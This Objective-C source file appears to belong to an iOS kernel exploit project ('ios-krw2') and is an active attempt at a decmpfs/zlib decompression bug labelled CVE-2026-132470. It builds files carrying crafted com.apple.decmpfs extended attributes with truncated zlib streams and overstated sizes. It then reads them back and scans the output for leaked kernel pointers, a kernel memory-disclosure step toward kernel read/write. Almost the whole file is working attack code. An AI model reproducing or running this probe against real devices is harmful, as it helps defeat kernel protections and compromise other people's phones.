//
//  decmpfs_kread.m
//  ios-krw2 — active attempt at CVE-2026-132470 / 112411 (Compression).
//
//  Hypothesis (from the 27.2.1 -> 27.3 AppleFSCompressionTypeZlib diff,
//  text+0x5404, +0xd0 B tail rewrite): the 27.2.1 zlib decode path trusts the
//  decmpfs header's uncompressed_size against a shorter stream and returns
//  pages whose tail was never initialised. Here we build inline (type 3)
//  decmpfs files with short/truncated zlib streams, read them back and look
//  for kernel pointer residue in the returned bytes.
//
//  If the xattr is refused by the sandbox/FS the probe logs the errno and
//  stops — nothing to crash on.
//

#import <Foundation/Foundation.h>
#import <sys/xattr.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <stdarg.h>
#import <zlib.h>

#import "decmpfs_kread.h"

extern void log_write(const char *msg);

static void ck_log(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void ck_log(const char *fmt, ...) {
    char b[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    log_write(b);
}

typedef struct __attribute__((packed)) {
    uint32_t magic;              // 0x636d7066
    uint32_t type;               // 3 = zlib inline xattr
    uint64_t uncompressed_size;
} decmpfs_hdr_t;

static size_t make_zlib(const uint8_t *in, size_t inlen, uint8_t *out, size_t outcap) {
    uLongf dstlen = (uLongf)outcap;
    if (compress2(out, &dstlen, in, (uLong)inlen, 1) != Z_OK) return 0;
    return (size_t)dstlen;
}

static size_t make_pattern(uint8_t *buf, size_t len, uint8_t seed) {
    for (size_t i = 0; i < len; i++) buf[i] = (uint8_t)(seed + i * 7);
    return len;
}

typedef struct {
    const char *name;
    uint64_t claimed_size;     // uncompressed_size written in header
    size_t   payload_len;      // logical source size for compress2
    size_t   truncate_by;      // bytes removed from the tail of the zlib stream
    int      variant;          // 0 = n/a
} ck_case_t;

static int run_case(const char *dir, const ck_case_t *cs) {
    char path[1200];
    snprintf(path, sizeof(path), "%s/decmpfs_%s.bin", dir, cs->name);

    uint8_t *plain = malloc(cs->payload_len ? cs->payload_len : 1);
    if (!plain) return 0;
    make_pattern(plain, cs->payload_len, 0x41);

    size_t zcap = compressBound((uLong)cs->payload_len) + 64;
    uint8_t *z = malloc(zcap);
    if (!z) { free(plain); return 0; }
    size_t zlen = make_zlib(plain, cs->payload_len, z, zcap);
    free(plain);
    if (!zlen) { free(z); return 0; }

    size_t send = zlen;
    if (cs->truncate_by && cs->truncate_by < send) send -= cs->truncate_by;

    size_t xlen = sizeof(decmpfs_hdr_t) + send;
    uint8_t *x = malloc(xlen);
    if (!x) { free(z); return 0; }
    decmpfs_hdr_t h;
    h.magic = 0x636d7066;
    h.type = 3;
    h.uncompressed_size = cs->claimed_size;
    memcpy(x, &h, sizeof(h));
    memcpy(x + sizeof(h), z, send);
    free(z);

    unlink(path);
    int fd = open(path, O_CREAT | O_RDWR, 0644);
    if (fd < 0) {
        ck_log("[ck] %s: open(create) failed errno=%d %s", cs->name, errno, strerror(errno));
        free(x);
        return 0;
    }
    close(fd);

    int rc1 = setxattr(path, "com.apple.decmpfs", x, xlen, 0, 0);
    int e1 = errno;
    free(x);
    if (rc1 != 0) {
        ck_log("[ck] %s: setxattr com.apple.decmpfs failed errno=%d %s", cs->name, e1, strerror(e1));
        return 0;
    }
    ck_log("[ck] %s: xattr set (claimed=%llu zlib_sent=%zu trunc_by=%zu)",
           cs->name, (unsigned long long)cs->claimed_size, send, cs->truncate_by);

    // Read it back — this is the kernel decmpfs -> AppleFSCompressionTypeZlib path.
    fd = open(path, O_RDONLY);
    if (fd < 0) {
        ck_log("[ck] %s: open(read) failed errno=%d %s", cs->name, errno, strerror(errno));
        return 0;
    }
    size_t cap = 0x40000;
    uint8_t *buf = malloc(cap);
    ssize_t total = 0;
    if (buf) {
        while ((size_t)total < cap) {
            ssize_t n = read(fd, buf + total, cap - (size_t)total);
            if (n <= 0) break;
            total += n;
        }
    }
    close(fd);
    if (!buf) return 0;

    int ptrs = 0;
    size_t nonff = 0;
    for (ssize_t i = 0; i + 8 <= total; i += 8) {
        uint64_t v;
        memcpy(&v, buf + i, 8);
        if ((v >> 40) == 0xffffffULL || (v >> 32) == 0xfffffff0ULL) {
            ptrs++;
            if (ptrs <= 8)
                ck_log("[ck] %s: kernel-ptr-like @ +0x%zx = 0x%016llx", cs->name, (size_t)i, (unsigned long long)v);
        }
        if (v != 0xffffffffffffffffULL && v != 0) nonff++;
    }
    ck_log("[ck] %s: read %zd bytes, ptr-like qwords=%d, nonzero=%zu (claim %llu)",
           cs->name, total, ptrs, nonff, (unsigned long long)cs->claimed_size);
    if (total > 0) {
        size_t show = (size_t)total < 32 ? (size_t)total : 32;
        char hex[3 * 32 + 1];
        for (size_t i = 0; i < show; i++) snprintf(hex + i * 3, 4, "%02x ", buf[i]);
        ck_log("[ck] %s: first bytes: %s", cs->name, hex);
    }
    free(buf);
    unlink(path);
    return ptrs;
}

int decmpfs_kread_probe(void) {
    @autoreleasepool {
        NSString *tmp = NSTemporaryDirectory();
        if (!tmp.length) {
            ck_log("[ck] no tmp dir");
            return 0;
        }
        const char *dir = tmp.fileSystemRepresentation;
        ck_log("[ck] ---- decmpfs (Compression) leak probe — CVE-2026-132470/112411 attempt ----");

        static const ck_case_t cases[] = {
            // name          claimed     plain     trunc   var
            { "claim64k_full", 0x10000,  0x200,    0,      0 },
            { "claim64k_short",0x10000,  0x200,    8,      0 },
            { "claim64k_trunc",0x10000,  0x400,    32,     0 },
            { "claim4k_small", 0x1000,   0x40,     4,      0 },
            { "claim256k_trunc",0x40000, 0x2000,   64,     0 },
            { "claim64k_tiny", 0x10000,  8,        3,      0 },
        };
        int total_ptrs = 0;
        for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
            total_ptrs += run_case(dir, &cases[i]);
        }
        ck_log("[ck] decmpfs probe done — total kernel-ptr-like qwords=%d", total_ptrs);
        return total_ptrs;
    }
}
